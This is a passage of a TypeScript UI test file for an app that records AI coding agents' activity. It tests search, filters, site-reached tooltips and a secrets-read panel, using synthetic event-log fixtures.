  // More of it is new again.
  recordings = recordings.map((r) => (r.id === "rec_r" ? { ...r, secret_reads: ["/p/.env", "/p/key.pem"] } : r));
  window.dispatchEvent(new Event("focus"));
  await waitFor(() => expect(result.current).toBe(3));
});

test("the sidebar shows no number when nothing was changed", async () => {
  recordings = [complete];
  const { result } = renderHook(() => useCount());
  // Let the read settle, then confirm it stays undefined rather than 0.
  await new Promise((r) => setTimeout(r, 10));
  expect(result.current).toBeUndefined();
});

const search = (words: string) => userEvent.type(screen.getByRole("searchbox", { name: "Search recordings" }), words);
const site = (body: string, times: number) => ({ kind: "site", body, times });

test("one search goes over every recording, and shows what it found in each and only that when opened", async () => {
  const s = 1e9;
  const run = (pid: number, t: number, args: string[], host?: string) => [
    { t: t * s, pid: 1, do: "start", child: pid },
    { t: t * s, pid, do: "args", args },
    ...(host ? [{ t: t * s, pid, do: "connect", to: "192.0.2.1:443", proto: "tcp", host }] : []),
    { t: t * s + 1, pid, do: "end", code: 0 },
  ];
  bodies = {
    rec_1: [
      jsonl([
        JSON.parse(begin),
        ...run(5, 2, ["git", "push"], "github.com"),
        ...run(6, 3, ["ls"]),
        ...run(7, 4, ["gh", "api"], "api.github.com"),
      ]),
    ],
  };
  render(<Page go={() => {}} />);
  await cards();
  expect(screen.queryByRole("status")).not.toBeInTheDocument();
  found = [
    { ...complete, matches: [site("github.com", 2), site("api.github.com", 1)] },
    { ...cut, matches: [site("api.github.com", 1)] },
  ];
  await search("github");
  expect(await screen.findByText("2 recordings match")).toBeInTheDocument();
  // Asked once, not for every letter.
  expect(looked).toEqual([{ q: "github" }]);
  const items = await cards();
  expect(items[0]).toHaveTextContent("github.com, 2 times");
  expect(items[1]).toHaveTextContent("api.github.com, once");
  const timeline = () => screen.getByRole("list", { name: "What the agent did" });
  expect(
    within(timeline())
      .getAllByRole("button")
      .map((b) => b.textContent),
  ).toEqual(["Ran gh api", "Ran git push"]);
  await userEvent.click(screen.getByRole("button", { name: "Show everything" }));
  expect(timeline()).toHaveTextContent("Codex started");
  expect(screen.getByText("Newest first")).toBeInTheDocument();
});

test("filters are asked of the server together, and all of them can be cleared", async () => {
  render(<Page go={() => {}} />);
  await cards();
  found = [];
  await userEvent.click(screen.getByRole("button", { name: /^Filter/ }));
  for (const box of ["Reached a site", "Failed", "Codex", "invoices"])
    await userEvent.click(await screen.findByRole("checkbox", { name: box }));
  await userEvent.click(screen.getByRole("radio", { name: "Last 7 days" }));
  expect(await screen.findByText("No recording matches")).toBeInTheDocument();
  await waitFor(() => expect(looked.at(-1)).toMatchObject({ did: "site,failed", agent: "Codex", project: "invoices" }));
  const days = (Date.now() - Date.parse(looked.at(-1)!.since!)) / 86_400_000;
  expect(Math.round(days)).toBe(7);
  await userEvent.keyboard("{Escape}");
  await userEvent.click(screen.getByRole("button", { name: "Clear filters" }));
  await waitFor(async () => expect(await cards()).toHaveLength(2));
});

test("what matches further back is loaded by itself, and a project's name shows all of its recording", async () => {
  bodies = { rec_1: [step(1, "one"), step(2, "two"), step(3, "three", long)], rec_3: [step(1, "one")] };
  render(<Page go={() => {}} />);
  await cards();
  found = [{ ...complete, matches: [{ kind: "command", body: "one", times: 1 }] }, { ...cut }];
  await search("one");
  expect(await screen.findByRole("button", { name: "Ran one" })).toBeInTheDocument();
  expect(screen.queryByRole("button", { name: /three/ })).not.toBeInTheDocument();
  await userEvent.click(within((await cards())[1]!).getByRole("button"));
  await screen.findByRole("button", { name: "Ran one" });
  expect(screen.queryByRole("button", { name: "Show everything" })).not.toBeInTheDocument();
});

test("when the timeline has nothing that matches it says so, with a way to everything", async () => {
  render(<Page go={() => {}} />);
  await cards();
  found = [{ ...complete, matches: [site("gone.test", 1)] }];
  await search("gone");
  expect(await screen.findByText("Nothing in the timeline matches.")).toBeInTheDocument();
  await userEvent.click(screen.getByRole("button", { name: "Show everything" }));
  expect(await screen.findByRole("list", { name: "What the agent did" })).toHaveTextContent("Codex started");
});

test("Home gets what was recorded, with the agents by the names the app has for them", async () => {
  const run = { id: "a", folder: "/p", began: 1, last: 2, secrets: [] };
  let all: unknown = [
    { ...run, agent: "Copilot" },
    { ...run, agent: "Codex" },
  ];
  mockApp((command: string) => (command === "plugin:recordings|recorded_here" ? all : null));
  expect((await recorded())!.map((r) => r.agent)).toEqual(["GitHub Copilot", "Codex"]);
  all = null; // nothing records here
  expect(await recorded()).toBeNull();
});

test("a recording is called what the agent calls the conversation, and the agent is told by its icon", async () => {
  const talk = { body: "c1", count: 1 };
  recordings = [
    { ...complete, title: "Fix the invoice totals", conversation: talk },
    {
      ...complete,
      id: "rec_0",
      name: "b.jsonl",
      conversation: talk,
      began_at: "2026-12-26T09:00:00Z",
      last_at: "2026-12-26T09:10:00Z",
    },
    { ...complete, id: "rec_5", folder: "/home/dana/site", title: null },
    { ...complete, id: "rec_6", folder: "/home/dana/tool", agent: "Homemade" },
  ];
  render(<Page go={() => {}} />);
  expect(await screen.findByRole("heading", { name: "Fix the invoice totals" })).toBeInTheDocument();
  const cards = screen.getAllByRole("listitem").map((l) => within(l).queryByRole("button")!);
  expect(cards[0]).toHaveTextContent(/^Fix the invoice totals.*Codex, invoices, /);
  expect(cards[1]).toHaveTextContent(/^site.*Codex, /);
  // Read aloud, and not seen where the icon says it.
  expect(within(cards[1]!).getByText(/^Codex/)).toHaveClass("sr-only");
  expect(within(cards[2]!).getByText(/^Homemade/)).not.toHaveClass("sr-only");
});

test("the sites reached are named in a tooltip, with the keyboard too", async () => {
  const to = (host: string, t = 7) => ({ t: t * 1e6, pid: 5, do: "connect", to: "192.0.2.1:443", host });
  bodies.rec_1 = [`${body}\n${jsonl([to("a.test"), to("b.test"), to("b.test", 8)])}`];
  render(<Page go={() => {}} />);
  const summary = within(await screen.findByRole("group", { name: "Summary" }));
  const sites = summary.getByRole("button", { name: /sites reached/ });
  act(() => sites.focus());
  const tip = await screen.findByRole("tooltip");
  expect(tip).toHaveTextContent(/b\.testa\.test/);
  const list = document.querySelector("[data-slot=tooltip-content] > span")!;
  const scrollBy = vi.fn();
  list.scrollBy = scrollBy;
  await userEvent.keyboard("{ArrowDown}{ArrowUp}x");
  expect(scrollBy.mock.calls).toEqual([[{ top: 44 }], [{ top: -44 }]]);
  // A press does not shut it.
  await userEvent.click(sites);
  expect(screen.getByRole("tooltip")).toBeInTheDocument();
});

test("sites further back than what is loaded come from the list, and those it does not name are counted", async () => {
  recordings = [{ ...complete, sites: 5, site_names: ["far.test", "near.test"] }];
  bodies.rec_1 = [begin, ...Array.from({ length: 3 }, () => body)];
  olderFails = false;
  pageFails = true;
  render(<Page go={() => {}} />);
  const summary = within(await screen.findByRole("group", { name: "Summary" }));
  act(() => summary.getByRole("button", { name: "5 sites reached" }).focus());
  expect(await screen.findByRole("tooltip")).toHaveTextContent("far.testnear.testand 3 more");
});

test("a secret read from a temporary file is told, also when the file is gone, and leads to no finding", async () => {
  const tmp = "/tmp/tmp.k3Jx81";
  recordings = [{ ...complete, secret_reads: [tmp, "/tmp/tmp.b"] }];
  const read = { pid: 5, do: "secret_read", program: "grep", temporary: true };
  bodies.rec_1 = [
    jsonl([
      { t: 1_000_000, pid: 1, do: "start", child: 5 },
      { t: 1_000_000, pid: 5, do: "args", args: ["grep", "KEY", tmp] },
      { t: 2_000_000, ...read, path: tmp },
      { t: 2_000_000, ...read, path: "/tmp/tmp.b" },
      { t: 3_000_000, pid: 5, do: "delete", path: tmp },
    ]),
  ];
  render(<Page go={() => {}} />);
  const box = within(await screen.findByRole("region", { name: "Secrets" }));
  await userEvent.click(box.getByRole("button", { name: /^2 temporary files with secrets read/ }));
  const rows = within(box.getByRole("list", { name: "Temporary files: Read" }));
  expect(rows.getByRole("button", { name: /k3Jx81/ })).toHaveTextContent("tmp.k3Jx81/tmpDeleted");
  expect(rows.getByRole("button", { name: /tmp\.b/ })).toHaveTextContent(/^tmp\.b\/tmp$/);
  expect(box.queryByRole("button", { name: /finding|Fix/ })).toBeNull();
});
